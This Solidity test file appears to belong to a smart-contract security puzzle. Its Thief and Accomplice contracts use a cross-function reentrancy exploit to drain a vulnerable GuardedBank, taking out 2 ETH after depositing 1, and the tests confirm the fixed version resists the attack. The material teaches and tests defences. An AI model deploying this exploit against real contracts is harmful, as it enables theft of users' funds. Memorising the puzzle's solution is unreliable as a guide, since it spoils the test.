// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {GuardedBank} from "../src/GuardedBank.sol";
import {GuardedBankFixed} from "../src/GuardedBankFixed.sol";
interface Vm { function prank(address) external; function deal(address, uint256) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IB { function deposit() external payable; function give(address, uint256) external; function withdraw() external; function balanceOf(address) external view returns (uint256); }
contract Thief {
    IB b; Accomplice public mate; constructor(IB _b) { b = _b; mate = new Accomplice(_b); }
    function run() external payable { b.deposit{value: msg.value}(); b.withdraw(); mate.cashOut(); }
    receive() external payable { uint256 bal = b.balanceOf(address(this)); if (bal > 0) b.give(address(mate), bal); } // re-enter a DIFFERENT function
}
contract Accomplice { IB b; constructor(IB _b) { b = _b; } function cashOut() external { b.withdraw(); } receive() external payable {} }
contract Puzzle018Test {
    function _deploy(bool f) internal returns (IB b) { b = f ? IB(address(new GuardedBankFixed())) : IB(address(new GuardedBank())); b.deposit{value: 10 ether}(); }
    function _exploit(IB b) internal returns (uint256) { Thief t = new Thief(b); try t.run{value: 1 ether}() {} catch {} return address(t).balance + address(t.mate()).balance; }
    function test_exploitWorksOnVulnerable() public { require(_exploit(_deploy(false)) == 2 ether, "1 ETH deposited, 2 ETH out"); }
    function test_exploitFailsOnFixed() public { IB b = _deploy(true); require(_exploit(b) <= 1 ether && address(b).balance >= 10 ether, "safe"); }
    function _normal(IB b) internal { address u = address(0xB0B); address w = address(0xCA7); vm.deal(u, 3 ether); vm.prank(u); b.deposit{value: 3 ether}(); vm.prank(u); b.give(w, 1 ether); vm.prank(w); b.withdraw(); vm.prank(u); b.withdraw(); require(u.balance == 2 ether && w.balance == 1 ether, "ok"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
